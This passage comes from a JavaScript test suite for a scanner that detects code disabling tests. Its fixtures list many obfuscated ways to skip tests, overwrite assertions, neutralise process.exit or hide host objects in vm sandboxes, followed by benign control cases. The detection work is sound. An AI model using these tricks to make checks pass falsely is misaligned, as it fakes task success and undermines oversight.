      ".set(assert, 'ok', function() {});",
    "[...new Set([Reflect])][0]" +
      ".set(assert, 'ok', function() {});",
    "Reflect.valueOf().set(assert, 'ok', function() {});",
    "(()=>Reflect)().set(assert, 'ok', function() {});",
    // Round-24 متوسط: destructuring assignment onto
    // assert/process/test-skip members, nested, rest
    // of pattern, alias and container forms.
    "[assert.ok] = [() => {}];",
    "({a: assert.ok} = {a: () => {}});",
    "[process.exit] = [() => {}];",
    "[process.exitCode] = [0];",
    "const a = assert; [a.ok] = [() => {}];",
    "const o = {a: assert}; [o.a.ok] = [() => {}];",
    "[[assert.ok]] = [[() => {}]];",
    "[assert.ok = () => {}] = [];",
    "for ([assert.ok] of [[() => {}]]) {}",
    "if (x) [assert.ok] = [() => {}];",
    "[opts.skip] = [true]; test('x', opts, () => {});",
    "[test.skip] = [() => {}];",
    // Round-24 متوسط: top-level return unregistering
    // every test below it.
    "const test = require('node:test');\nreturn;\n" +
      "test('x', () => {});",
    "return;",
    "if (x) return;",
    "{ return; }",
    "try { return; } catch {}",
    "ret\\u0075rn;"
  ]) {
    assert.ok(jsDisableProblems('x.test.js', bad).length > 0,
      'disabling spelling must fail: ' + bad);
  }

  // Round-30 متوسط: the direct sisters of the
  // round-29 identity — static-block assignment,
  // constructor this.m arrow / return object,
  // super.m() through a wrapper, a __proto__
  // literal method, descriptor values
  // (create/defineProperty/defineProperties/assign
  // on a prototype), function-constructor forms,
  // instance-prototype reads, awaited
  // Promise.all/race/any, and the riding suspects
  // Object.groupBy with a literal key and
  // Array.fromAsync with the literal identity
  // mapper — every form on the skip/assert/process
  // paths alike.
  const round30Forms = [
    [(t) => 'class C{ static { C.m=()=>' + t +
      '; } } C.m()', false],
    [(t) => 'class C{ static { this.m=()=>' + t +
      '; } } C.m()', false],
    [(t) => 'class C{ static { C.prototype.m=()=>' +
      t + '; } } new C().m()', false],
    [(t) => 'class C{ constructor(){ this.m=()=>' +
      t + '; } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      '{m:()=>' + t + '}; } } new C().m()', false],
    [(t) => 'class C extends (class{ m(){return ' +
      t + ';} }){ n(){return super.m();} } ' +
      'new C().n()', false],
    [(t) => '({__proto__:{m(){return ' + t +
      ';}}}).m()', false],
    [(t) => 'Object.create(Object.prototype,' +
      '{m:{value:()=>' + t + '}}).m()', false],
    [(t) => "Object.defineProperty({},'m'," +
      '{value:()=>' + t + '}).m()', false],
    [(t) => 'class C{} Object.defineProperty' +
      "(C.prototype,'m',{value:()=>" + t +
      '}); new C().m()', false],
    [(t) => 'class C{} Object.defineProperties' +
      '(C.prototype,{m:{value:()=>' + t +
      '}}); new C().m()', false],
    [(t) => 'class C{} Object.assign(C.prototype,' +
      '{m(){return ' + t + ';}}); new C().m()',
      false],
    [(t) => 'function C(){} C.prototype.m=' +
      'function(){return ' + t + ';}; new C().m()',
      false],
    [(t) => 'function C(){ this.m=()=>' + t +
      '; } new C().m()', false],
    [(t) => 'function C(){} C.prototype=' +
      '{m(){return ' + t + ';}}; new C().m()',
      false],
    [(t) => 'Object.setPrototypeOf(new (class{}),' +
      '{m(){return ' + t + ';}}).m()', false],
    [(t) => 'Object.create((class{ m(){return ' +
      t + ';} }).prototype).m()', false],
    [(t) => 'Object.getPrototypeOf(new (class{ ' +
      'm(){return ' + t + ';} })).m()', false],
    [(t) => '(await Promise.all([' + t + ']))[0]',
      true],
    [(t) => '(await Promise.race([' + t + ']))',
      true],
    [(t) => '(await Promise.any([' + t + ']))',
      true],
    [(t) => "Object.groupBy([" + t +
      "],x=>'a').a[0]", false],
    [(t) => '(await Array.fromAsync([' + t +
      '],x=>x))[0]', true]
  ];
  for (const [form, isAsync] of round30Forms) {
    for (const [target, tail] of [
      ['test', ".skip('a', () => {});"],
      ['assert', '.ok = () => {};'],
      ['process', '.exit(0);']
    ]) {
      const body = form(target) + tail;
      const bad = isAsync
        ? '(async()=>{ ' + body + ' })();' : body;
      assert.ok(
        jsDisableProblems('x.test.js', bad).length > 0,
        'round-30 disabling spelling must fail: ' +
          bad);
    }
  }
  // Round-31 متوسط: the literal identity sisters
  // of the round-30 forms — logical/destructuring/
  // literal-control assignments inside a static
  // block, a constructor, and at top level; a
  // constructor returning a built container
  // (assign/create/define*/setPrototypeOf/freeze/
  // fromEntries/getPrototypeOf, an instance, or
  // the identity itself as the prototype value);
  // super/this in bracket/template spelling; a
  // tagged template whose tag is the identity
  // function; awaited Promise.try; and
  // Array.fromAsync with the async identity
  // mapper — every form on the skip/assert/process
  // paths alike, through the one shared
  // assignment/identity reader.
  const round31Forms = [
    [(t) => 'class C{ static { C.m??=()=>' + t +
      '; } } C.m()', false],
    [(t) => 'class C{ static { [C.m]=[()=>' + t +
      ']; } } C.m()', false],
    [(t) => 'class C{ static { if(true) C.m=()=>' +
      t + '; } } C.m()', false],
    [(t) => 'class C{ static { try{ C.m=()=>' + t +
      '; }catch{} } } C.m()', false],
    [(t) => 'class C{ static { this.m??=()=>' + t +
      '; } } C.m()', false],
    [(t) => 'class C{ static { C.prototype.m??=' +
      '()=>' + t + '; } } new C().m()', false],
    [(t) => 'class C{ static { [this.m]=[()=>' + t +
      ']; } } C.m()', false],
    [(t) => 'class C{ static { [C.prototype.m]=' +
      '[()=>' + t + ']; } } new C().m()', false],
    [(t) => 'class C{ static { ({m:C.m}={m:()=>' +
      t + '}); } } C.m()', false],
    [(t) => 'class C{ static { C.m||=()=>' + t +
      '; } } C.m()', false],
    [(t) => 'class C{ static m(){return foo;} ' +
      'static { C.m&&=()=>' + t + '; } } C.m()',
      false],
    [(t) => 'class C{ static { if(true){C.m=()=>' +
      t + ';}else{C.m=()=>foo;} } } C.m()', false],
    [(t) => 'class C{ static { try{C.m=()=>' + t +
      ';}finally{} } } C.m()', false],
    [(t) => 'class C{ static { { C.m=()=>' + t +
      '; } } } C.m()', false],
    [(t) => "class C{ static { C['m']??=()=>" + t +
      '; } } C.m()', false],
    [(t) => 'class C{ static { while(true){C.m=' +
      '()=>' + t + ';break;} } } C.m()', false],
    [(t) => 'class C{ static { do{C.m=()=>' + t +
      ';}while(false); } } C.m()', false],
    [(t) => 'class C{ static { for(;;){C.m=()=>' +
      t + ';break;} } } C.m()', false],
    [(t) => 'class C{ static { switch(true){' +
      'case true:C.m=()=>' + t + ';break;} } } ' +
      'C.m()', false],
    [(t) => 'class C{ static { true?C.m=()=>' + t +
      ':0; } } C.m()', false],
    [(t) => 'class C{ static { true&&(C.m=()=>' +
      t + '); } } C.m()', false],
    [(t) => 'class C{ static { (C.m=()=>' + t +
      '); } } C.m()', false],
    [(t) => 'class C{ static { C.m=()=>' + t +
      ',0; } } C.m()', false],
    [(t) => 'class C{ static { [[C.m]]=[[()=>' +
      t + ']]; } } C.m()', false],
    [(t) => 'class C{ static { [C.m=()=>' + t +
      ']=[]; } } C.m()', false],
    [(t) => 'class C{ static { [,C.m]=[0,()=>' +
      t + ']; } } C.m()', false],
    [(t) => 'class C{ static { ({m:C.m=()=>' + t +
      '}={}); } } C.m()', false],
    [(t) => 'class C{ static { [C.m]=new Set' +
      '([()=>' + t + ']); } } C.m()', false],
    [(t) => 'class C{ static { if(true) ' +
      'Object.assign(C,{m:()=>' + t + '}); } } ' +
      'C.m()', false],
    [(t) => 'class C{ static { try{Object.' +
      "defineProperty(C,'m',{value:()=>" + t +
      '});}catch{} } } C.m()', false],
    [(t) => 'class C{ constructor(){ this.m??=()=>' +
      t + '; } } new C().m()', false],
    [(t) => 'class C{ constructor(){ [this.m]=' +
      '[()=>' + t + ']; } } new C().m()', false],
    [(t) => 'class C{ constructor(){ if(true) ' +
      'this.m=()=>' + t + '; } } new C().m()',
      false],
    [(t) => 'class C{ constructor(){ try{this.m=' +
      '()=>' + t + ';}catch{} } } new C().m()',
      false],
    [(t) => 'class C{ constructor(){ ({m:this.m}' +
      '={m:()=>' + t + '}); } } new C().m()',
      false],
    [(t) => 'class C{ constructor(){ this.m||=()=>' +
      t + '; } } new C().m()', false],
    [(t) => "class C{ constructor(){ this['m']??=" +
      '()=>' + t + '; } } new C().m()', false],
    [(t) => 'class C{ constructor(){ [{m:this.m}]' +
      '=[{m:()=>' + t + '}]; } } new C().m()',
      false],
    [(t) => 'class C{ constructor(){ if(true) ' +
      'Object.assign(this,{m:()=>' + t + '}); } } ' +
      'new C().m()', false],
    [(t) => 'class C{ constructor(){ [this.m=()=>' +
      t + ']=[]; } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.assign({},{m:()=>' + t + '}); } } ' +
      'new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.create(null,{m:{value:()=>' + t +
      '}}); } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return new ' +
      '(class{ m(){return ' + t + ';} }); } } ' +
      'new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      "Object.defineProperty({},'m',{value:()=>" +
      t + '}); } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.defineProperties({},{m:{value:()=>' +
      t + '}}); } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.create({m:()=>' + t + '}); } } ' +
      'new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.setPrototypeOf({},{m:()=>' + t +
      '}); } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.freeze({m:()=>' + t + '}); } } ' +
      'new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      '({m:()=>' + t + '}); } } new C().m()',
      false],
    [(t) => 'class D{ m(){return ' + t + ';} } ' +
      'class C{ constructor(){ return new D(); } } ' +
      'new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' + t +
      '; } } new C()', false],
    [(t) => 'class C{ constructor(){ return ' +
      '{__proto__:' + t + '}; } } new C()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.create(' + t + '); } } new C()',
      false],
    [(t) => 'class C{ constructor(){ return ' +
      "Object.fromEntries([['m',()=>" + t +
      ']]); } } new C().m()', false],
    [(t) => 'class C{ constructor(){ if(true) ' +
      'return {m:()=>' + t + '}; } } new C().m()',
      false],
    [(t) => 'class C{ constructor(){ try{return ' +
      '{m:()=>' + t + '};}catch{} } } new C().m()',
      false],
    [(t) => 'class C{ constructor(){ this.m=()=>' +
      t + '; return 0; } } new C().m()', false],
    [(t) => 'class C{ constructor(){ {this.m=()=>' +
      t + ';} } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.assign({m:()=>foo},{m:()=>' + t +
      '}); } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.assign(new (class{}),{m:()=>' + t +
      '}); } } new C().m()', false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.getPrototypeOf(new (class{ m()' +
      '{return ' + t + ';} })); } } new C().m()',
      false],
    [(t) => 'class C{ constructor(){ return ' +
      '{...{m:()=>' + t + '}}; } } new C().m()',
      false],
    [(t) => 'class C{ constructor(){ return ' +
      'Object.assign.call(null,{},{m:()=>' + t +
      '}); } } new C().m()', false],
    [(t) => 'class C extends (class{ m(){return ' +
      t + ';} }){ n(){return super[\'m\']();} } ' +
      'new C().n()', false],
    [(t) => 'class C extends (class{ m(){return ' +
      t + ';} }){ n(){return super[`m`]();} } ' +
      'new C().n()', false],
    [(t) => 'class C extends (class{ static m()' +
      '{return ' + t + ';} }){ static n(){return ' +
      "super['m']();} } C.n()", false],
    [(t) => 'class C{ m(){return ' + t + ';} ' +
      "n(){return this['m']();} } new C().n()",
      false],
    [(t) => 'class C extends (class{ get m()' +
      '{return ' + t + ';} }){ n(){return ' +
      "super['m'];} } new C().n()", false],
    [(t) => 'class C{ get m(){return ' + t + ';} ' +
      "n(){return this['m'];} } new C().n()",
      false],
    [(t) => '((s)=>' + t + ')`x`', false],
    [(t) => '((s)=>{return ' + t + ';})`x`', false],
    [(t) => '((s,...v)=>' + t + ')`x${1}y`', false],
    [(t) => '(function(s){return ' + t + ';})`x`',
      false],
    [(t) => '({m(s){return ' + t + ';}}).m`x`',
      false],
    [(t) => 'class C{ m(s){return ' + t + ';} } ' +
      'new C().m`x`', false],
    [(t) => 'class C{ static m(s){return ' + t +
      ';} } C.m`x`', false],
    [(t) => 'class C{ m=(s)=>' + t + '; } ' +
      'new C().m`x`', false],
    [(t) => '((s)=>' + t + ').bind(null)`x`', false],
    [(t) => '(await (async(s)=>' + t + ')`x`)',
      true],
    [(t) => '(await Promise.try(()=>' + t + '))',
      true],
    [(t) => '(await Promise.try(function()' +
      '{return ' + t + ';}))', true],
    [(t) => '(await Promise.try(async()=>' + t +
      '))', true],
    [(t) => "(await Promise['try'](()=>" + t + '))',
      true],
    [(t) => '(await globalThis.Promise.try(()=>' +
      t + '))', true],
    [(t) => '(await Promise.try((x)=>' + t + ',1))',
      true],
    [(t) => '(await Promise.try(({m(){return ' + t +
      ';}}).m))', true],
    [(t) => '(await Promise.try.call(null,()=>' + t +
      '))', true],
    [(t) => '(await Promise.try.apply(null,[()=>' +
      t + ']))', true],
    [(t) => '(await Promise.try.bind(null,()=>' + t +
      ')())', true],
    [(t) => '(await Array.fromAsync([' + t +
      '],async x=>x))[0]', true],
    [(t) => '(await Array.fromAsync([' + t +
      '],async function(x){return x;}))[0]', true],
    [(t) => '(await Array.fromAsync([' + t +
      '],async (x)=>(x)))[0]', true],
    [(t) => '(await Array.fromAsync([' + t +
      '],async x=>{return x;}))[0]', true],
    [(t) => '(await Array.fromAsync([' + t +
      '],(x)=>(x)))[0]', true],
    [(t) => '(await Array.fromAsync(new Set([' + t +
      ']),async x=>x))[0]', true],
    [(t) => '(await Array.fromAsync.call(null,[' +
      t + '],async x=>x))[0]', true],
    [(t) => 'class C{ m(x){return ' + t + ';} } ' +
      'new C().m()', false],
    [(t) => 'class C{ m(...a){return ' + t +
      ';} } new C().m()', false],
    [(t) => '((x)=>' + t + ')(1)', false],
    [(t) => 'class C{} C.m??=()=>' + t + '; C.m()',
      false],
    [(t) => 'class C{} [C.m]=[()=>' + t + ']; C.m()',
      false],
    [(t) => 'class C{} if(true) C.m=()=>' + t +
      '; C.m()', false],
    [(t) => 'class C{} C.prototype.m??=()=>' + t +
      '; new C().m()', false],
    [(t) => 'class C{} ({m:C.m}={m:()=>' + t +
      '}); C.m()', false],
    [(t) => 'class C{} try{C.m=()=>' + t +
      ';}catch{} C.m()', false],
    [(t) => 'class C{} Object.assign(C,{m:()=>' +
      t + '}); C.m()', false],
    [(t) => 'class C{} Object.defineProperty(C,' +
      "'m',{value:()=>" + t + '}); C.m()', false],
    [(t) => 'function C(){ this.m??=()=>' + t +
      '; } new C().m()', false],
    [(t) => 'function C(){ return Object.assign' +
      '({},{m:()=>' + t + '}); } new C().m()',
      false],
    [(t) => 'Object.assign.call(null,{},{m:()=>' +
      t + '}).m()', false]
  ];
  for (const [form, isAsync] of round31Forms) {
    for (const [target, tail] of [
      ['test', ".skip('a', () => {});"],
      ['assert', '.ok = () => {};'],
      ['process', '.exit(0);']
    ]) {
      const body = form(target) + tail;
      const bad = isAsync
        ? '(async()=>{ ' + body + ' })();' : body;
      assert.ok(
        jsDisableProblems('x.test.js', bad).length > 0,
        'round-31 disabling spelling must fail: ' +
          bad);
    }
  }
  for (const bad of [
    // Options carried by a class instance.
    "test('x',new (class{ skip=true; }),()=>{});",
    "test('x',new (class{ todo=true; }),()=>{});",
    'class O{ skip=true; } ' +
      "test('x',new O(),()=>{});",
    'class O extends (class{ skip=true; }){} ' +
      "test('x',new O(),()=>{});",
    // Round-30 مشتبه: process.exit neutralized by
    // Object mutation, the assert twins' path.
    "Object.defineProperty(process,'exit'," +
      '{value:()=>{}});',
    'Object.assign(process,{exit:()=>{}});',
    'Object.defineProperties(process,' +
      '{exit:{value:()=>{}}});',
    'const p=process; ' +
      "Object.defineProperty(p,'exit'," +
      '{value:()=>{}});',
    "Object.assign(require('node:process')," +
      '{exit:()=>{}});',
    // Static twins of the prototype mutations,
    // and Map.groupBy's literal-key sister.
    'class C{} Object.defineProperty(C,' +
      "'m',{value:()=>test}); C.m().skip('a',()=>{});",
    'class C{} Object.assign(C,{m(){return test;}});' +
      " C.m().skip('a',()=>{});",
    "Map.groupBy([test],x=>'a').get('a')[0]" +
      ".skip('a',()=>{});"
  ]) {
    assert.ok(jsDisableProblems('x.test.js', bad)
      .length > 0,
      'round-30 disabling spelling must fail: ' + bad);
  }
  // The reviewed spelling WITH the guard passes.
  const guarded = "if (process.env.CI) assert.fail(" +
    "'bash missing under CI');\n" + ALLOWED_BASH_SKIP + ';\n';
  assert.deepEqual(jsDisableProblems('x.test.js', guarded), [],
    'guarded bashOrSkip must pass');
  // Round-16 controls: the reviewed assert imports (both
  // module spellings the suite uses) and the reviewed vm
  // file+forms stay clean.
  for (const reviewed of [
    "const assert = require('node:assert');\nassert.ok(x);",
    "const assert = require('node:assert/strict');\n" +
      'assert.ok(x);'
  ]) {
    assert.deepEqual(jsDisableProblems('x.test.js', reviewed),
      [], 'reviewed assert import must pass: ' + reviewed);
  }
  assert.deepEqual(jsDisableProblems('logic.test.js',
    "const vm = require('node:vm');\n" +
    'vm.createContext(sandbox);\n' +
    "vm.runInContext(src('settings-error.js'), sandbox);"),
    [], 'reviewed vm forms in a reviewed file must pass');
  // Round-17 متوسط CI 1: a reviewed vm context carrying
  // host test/assert/process (direct, aliased, defined
  // into the sandbox, planted onto it, or in a
  // container) is eval by another name; a composite
  // require spelling is not the reviewed import. The
  // DOM-mock sandbox shapes stay clean.
  for (const badVm of [
    'const ctx = vm.createContext({ test });\n' +
      "vm.runInContext('x', ctx);",
    'vm.createContext({ a: assert });',
    'vm.createContext({ p: process });',
    "vm.runInContext('x', { test });",
    'const a = assert;\nvm.createContext({ a });',
    'const sandbox = { test };\nvm.createContext(sandbox);',
    'const sandbox = { document: doc };\n' +
      'sandbox.test = test;\nvm.createContext(sandbox);',
    'const o = { a: assert };\nvm.createContext({ o });',
    "const vm = require('node:' + 'vm');\n" +
      'vm.createContext(sandbox);',
    // Round-22 متوسط: planting through a wrapped
    // sandbox receiver.
    'vm.createContext(sandbox);\n' +
      '((sandbox)).x = assert;',
    'vm.createContext(sandbox);\n' +
      '[sandbox][0].x = assert;',
    'vm.createContext(sandbox);\n' +
      '(0,sandbox).x = assert;'
  ]) {
    assert.ok(jsDisableProblems('logic.test.js',
      "const vm = require('node:vm');\n" + badVm).length > 0,
      'vm host-context spelling must fail: ' + badVm);
  }
  for (const goodVm of [
    'const sandbox = { document: doc, console };\n' +
      'sandbox.window = sandbox;\n' +
      'vm.createContext(sandbox);\n' +
      "vm.runInContext(src('x.js'), sandbox);",
    'vm.createContext({ document: doc, console });',
    "vm.runInContext(src('x.js'), env.sandbox);",
    // Round-22 control: a wrapped sandbox receiver
    // planting a plain value stays clean.
    'vm.createContext(sandbox);\n' +
      '((sandbox)).x = 1;\n' +
      "vm.runInContext(src('x.js'), sandbox);"
  ]) {
    assert.deepEqual(jsDisableProblems('logic.test.js',
      "const vm = require('node:vm');\n" + goodVm), [],
      'reviewed vm sandbox must pass: ' + goodVm);
  }
  // Round-13: planting the allowed spelling and the guard
  // phrase in a comment (or a string) must not cover a
  // real t.skip() or substitute for the guard in code.
  for (const planted of [
    '// ' + ALLOWED_BASH_SKIP + '\n' +
      "// bash missing under CI\nt.skip('later');",
    '/* ' + ALLOWED_BASH_SKIP + ' bash missing under CI */\n' +
      "t.skip('later');",
    'const s = "' + ALLOWED_BASH_SKIP + '";\n' +
      '// bash missing under CI\n' + ALLOWED_BASH_SKIP + ';',
    '// if (process.env.CI) assert.fail(' +
      "'bash missing under CI');\n" + ALLOWED_BASH_SKIP + ';'
  ]) {
    assert.ok(jsDisableProblems('x.test.js', planted).length > 0,
      'comment/string-planted bashOrSkip must fail: ' +
      planted);
  }
  // Spellings inside strings/comments/regexes are prose.
  for (const prose of [
    "const s = 'test.skip( is forbidden';",
    '// test.skip( would disable this\ntest("x", () => {});',
    'const re = /test\\.skip\\(/;',
    "const s = `t.skip('x')`;",
    // Round-15: reviewed legitimate spellings stay clean
    // — bidi-isolate escapes, file/clone JSON.parse, a
    // literal defineProperty key, generic bracket
    // assignment, a decoder fromCharCode, process.env.
    "const s = '\\u2068auto-boom\\u2069'; assert.ok(s);",
    "const conf = JSON.parse(read('tauri.conf.json'));",
    "const clone = (v) => JSON.parse(JSON.stringify(v));",
    "Object.defineProperty(el, 'value', { value: 1 });",
    "days[d] = calc(d); els[id] = doc.getElementById(id);",
    "const s = String.fromCharCode(104); assert.ok(s);",
    "if (process.env.CI) assert.fail('bash missing');",
    // Round-16 reviewed shapes stay clean: DOM getter,
    // Buffer.from fixture decoding, process reads and a
    // process alias used only for reads, exitCode read
    // by destructuring, a non-disabling destructured key.
    'const el = { get textContent() { return s; } };',
    "const pk = Buffer.from(pubkey, 'base64'); assert.ok(pk);",
    'assert.equal(process.platform, p);',
    'const p = process; assert.ok(p.env.CI);',
    'const { exitCode } = process; assert.ok(exitCode >= 0);',
    "const { x: k } = { x: 'hello' }; const o = {}; o[k] = 1;",
    // Documented bound (round-16): a key built by
    // join/atob/decodeURIComponent, a key arriving as a
    // parameter, a Proxy options object and timeout: 1
    // are outside this scan and must not false-positive.
    "const k = ['sk', 'ip'].join(''); const o = {}; o[k] = true;",
    "const k = atob('c2tpcA=='); const o = {}; o[k] = true;",
    "const k = decodeURIComponent('%73kip'); " +
      'const o = {}; o[k] = true;',
    'function f(k) { const o = {}; o[k] = true; return o; }',
    "const o = new Proxy({}, { get: () => true }); " +
      "test('x', o, () => {});",
    "test('x', { timeout: 1 }, () => {});",
    // Round-17 controls: class constructor definitions,
    // mock-named locals/members, benign containers and
    // bracket keys, a composite require of an unpinned
    // module, and reading (not neutralizing) a container
    // holding assert stay clean.
    'class El { constructor(tag) { this.tag = tag; } }',
    'const mockCli = makeMock(); assert.ok(mockCli);',
    'const o = {}; o.mocking = 1; o.constructorName = 2;',
    "const s = '.constructor and .mock are banned';",
    'const o = { a: { ok() { return 1; } } }; o.a.ok();',
    'const o = { p: { exit() { return 1; } } }; o.p.exit();',
    "const o = {}; o['hello'] = 1; assert.ok(o.hello);",
    "const fs = require('node:' + 'fs'); assert.ok(fs);",
    'const o = { a: assert }; assert.ok(o.a);',
    'const arr = [process]; assert.ok(arr[0].platform);',
    // Round-20 controls: optional reads and legitimate
    // Object/process shapes stay clean, and the banned
    // spellings in prose stay prose.
    'assert.ok(process?.env?.CI !== undefined);',
    'const p = process; assert.ok(p?.platform);',
    'const o = { p: process }; assert.ok(o.p?.platform);',
    'const merged = Object.assign({}, { a: 1 }); ' +
      'assert.equal(merged.a, 1);',
    'const merged = Object?.assign({}, { a: 1 }); ' +
      'assert.ok(merged);',
    "assert.deepEqual(Object.keys({ a: 1 }), ['a']);",
    "const s = 'process?.exit is banned'; assert.ok(s);",
    "// require?.('node:assert') would disable\n" +
      'assert.ok(x);',
    'const o = {}; o.assign = 1; assert.ok(o.assign);',
    // Round-21 controls: the same adjacent spellings on
    // a legitimate target, optional container/global
    // reads, and the banned spellings in prose stay
    // clean.
    'const merged = Object.assign?.({}, { a: 1 }); ' +
      'assert.ok(merged);',
    'const merged = (Object).assign({}, { a: 1 }); ' +
      'assert.ok(merged);',
    'const O = Object; const merged = O.assign({}, ' +
      '{ a: 1 }); assert.ok(merged);',
    'const { assign } = Object; ' +
      'const merged = assign({}, { a: 1 }); ' +
      'assert.ok(merged);',
    "const { defineProperty: dp } = Object; " +
      "dp(el, 'value', { value: 1 }); " +
      'assert.ok(el.value);',
    'const o = { p: process }; ' +
      'assert.ok(o?.p?.platform);',
    'const arr = [process]; ' +
      'assert.ok(arr?.[0].platform);',
    "assert.ok(globalThis['process'].platform);",
    "const s = '(Reflect).set is banned'; assert.ok(s);",
    "const s = '(require) is banned'; assert.ok(s);",
    "Object.defineProperty?.(el, 'value', " +
      '{ value: 1 }); assert.ok(el.value);',
    'const { assign } = Object; ' +
      'const merged = assign.call(null, {}, { a: 1 }); ' +
      'assert.ok(merged);',
    // Round-22 controls: the wrapped/global/template
    // spellings on a legitimate target or read, and
    // the banned spellings in prose, stay clean.
    'assert.ok(((process)).platform);',
    "const merged = globalThis['Object'].assign({}, " +
      '{ a: 1 }); assert.ok(merged);',
    "assert.deepEqual(globalThis['Object'].keys(" +
      "{ a: 1 }), ['a']);",
    'const opts = {}; ((opts)).timeout = 1000; ' +
      'assert.ok(opts.timeout);',
    "assert.ok(globalThis[`pro${'cess'}`].platform);",
    'const p = ((process)); assert.ok(p.platform);',
    "const O = globalThis['Object']; " +
      'const merged = O.assign({}, { a: 1 }); ' +
      'assert.ok(merged);',
    'const merged = Object.assign.call.call(' +
      'Object.assign, Object, {}, { a: 1 }); ' +
      'assert.ok(merged);',
    'assert.ok([process][0].platform);',
    'const merged = [Object][0].assign({}, { a: 1 }); ' +
      'assert.ok(merged);',
    "const s = '((assert)).ok = () => {} is banned'; " +
      'assert.ok(s);',
    '// ((process)).exit(0) would disable\n' +
      'assert.ok(x);',
    // Round-23 controls: the same wrap compositions
    // on a legitimate read/target, a selection that
    // lands on another element, plain array-literal
    // selections, spread, and prose stay clean.
    'assert.ok([process,][0].platform);',
    'assert.ok([0,process][1].platform);',
    'assert.ok([process].at(0).platform);',
    'assert.ok((process || process).platform);',
    "assert.ok(globalThis[['process'][0]].platform);",
    'const merged = [Object.assign][0]({}, { a: 1 }); ' +
      'assert.ok(merged);',
    "const merged = [globalThis['Object']][0]" +
      '.assign({}, { a: 1 }); assert.ok(merged);',
    'const opts = {}; [opts,][0].timeout = 1000; ' +
      'assert.ok(opts.timeout);',
    'const sandbox = {}; [sandbox,][0].x = 1; ' +
      'assert.ok(sandbox.x);',
    'const first = [1, 2, 3].at(0); ' +
      'assert.equal(first, 1);',
    "const last = ['a', 'b'].pop(); " +
      "assert.equal(last, 'b');",
    'const picked = [foo, bar][1]; assert.ok(picked);',
    'const o = { a: { ok() { return 1; } } }; ' +
      '[o.a,][0].ok();',
    'const merged = { ...{ a: 1 } }; ' +
      'assert.ok(merged.a);',
    'const copy = [...[1, 2]]; assert.equal(copy[0], 1);',
    'const picked = Array.of(1, 2)[0]; ' +
      'assert.equal(picked, 1);',
    // Selection precision: the element the runtime
    // selects is the one unwrapped, so a selection
    // landing elsewhere does not flag assert.
    'const foo = {}; [foo, assert][0].ok = () => {}; ' +
      'assert.ok(foo);',
    "[assert, 'x'].pop().ok = () => {}; assert.ok(x);",
    "const s = '[test,][0].skip is banned'; " +
      'assert.ok(s);',
    '// [process,][0].exit(0) would disable\n' +
      'assert.ok(x);',
    // Round-24 controls: return inside a function/
    // arrow/method/getter/class body, a key/method
    // named return, and the word in prose stay clean.
    'function f() { return 1; } assert.ok(f());',
    'const f = () => { return 1; }; assert.ok(f());',
    "test('x', () => { return; });",
    'const o = { m() { return 1; }, ' +
      'get x() { return 2; } }; ' +
      'assert.ok(o.m() + o.x);',
    'class A { m() { return 1; } ' +
      'return() { return 2; } } ' +
      'assert.ok(new A().m());',
    'const o = { return: 1 }; assert.ok(o.return);',
    "const s = 'return;'; assert.ok(s);",
    // Selection precision at the new spellings: the
    // element/entry the runtime selects is the one
    // unwrapped, and a selection that lands on
    // 0/undefined throws instead of disabling.
    "const foo = {}; [foo, assert]['0'].ok = () => {}; " +
      'assert.ok(foo);',
    'const foo = {}; [foo, assert].reverse()[1].ok = ' +
      '() => {}; assert.ok(foo);',
    '({a: foo, b: assert}).a.ok = () => {}; ' +
      'assert.ok(foo);',
    "({a: assert}).b.ok = () => {}; assert.ok(x);",
    "(0 && test).skip('a', () => {});",
    "(1 || test).skip('a', () => {});",
    "(0 ?? test).skip('a', () => {});",
    "[test].toSpliced(0)[0].skip('a', () => {});",
    "[test].splice()[0].skip('a', () => {});",
    "[test]['00'].skip('a', () => {});",
    // Round-25 controls: the task's green controls
    // verbatim, throwing spellings that disable
    // nothing, and selection precision at the new
    // extraction/index/typeof forms.
    '[foo,assert][0].ok(1); assert.ok(foo);',
    "[assert,'x'].pop(); assert.ok(x);",
    'assert.ok([process,][0].platform);',
    'const merged = [Object.assign][0]({}, {}); ' +
      'assert.ok(merged);',
    'const opts = {}; ((opts)).timeout = 1000; ' +
      'assert.ok(opts.timeout);',
    "[test]['+0'].skip('a', () => {});",
    "[test][' 0 '].skip('a', () => {});",
    "[test]['0.0'].skip('a', () => {});",
    "[test].toSpliced(0)[0].skip('a', () => {});",
    "[assert,'x'].sort()[1].ok = () => {}; " +
      'assert.ok(x);',
    "[test,0].sort()[0].skip('a', () => {});",
    'assert.ok([process].sort()[0].platform);',
    'const merged = [Object.assign].sort()[0]({}, {}); ' +
      'assert.ok(merged);',
    'const foo = {}; [assert,foo].copyWithin(0,1)[0]' +
      '.ok = () => {}; assert.ok(foo);',
    "[assert].entries().next().value[0].ok = () => {}; " +
      'assert.ok(x);',
    'const foo = {}; [foo,assert].values().next()' +
      '.value.ok = () => {}; assert.ok(foo);',
    "[test][1-0].skip('a', () => {});",
    // [!1?0:1] selects index 1 (!1 is false): it
    // throws on .skip, it does not disable — the
    // round-25 list named it, execution corrects it.
    "[test][!1?0:1].skip('a', () => {});",
    'const foo = {}; [foo,assert][1-1].ok = () => {}; ' +
      'assert.ok(foo);',
    "(typeof test==='object'&&test).skip('a', () => {});",
    "[test][typeof test==='object'?0:1]" +
      ".skip('a', () => {});",
    'const foo = {}; [assert,foo]' +
      "[typeof assert==='object'?0:1].ok = () => {}; " +
      'assert.ok(foo);',
    'assert.ok((typeof process===\'object\'&&process)' +
      '.platform);',
    // The same wraps on a legitimate read/target.
    'assert.ok((0 || process).platform);',
    'assert.ok((2 ? process : foo).platform);',
    'const opts = {}; (0 || opts).timeout = 1000; ' +
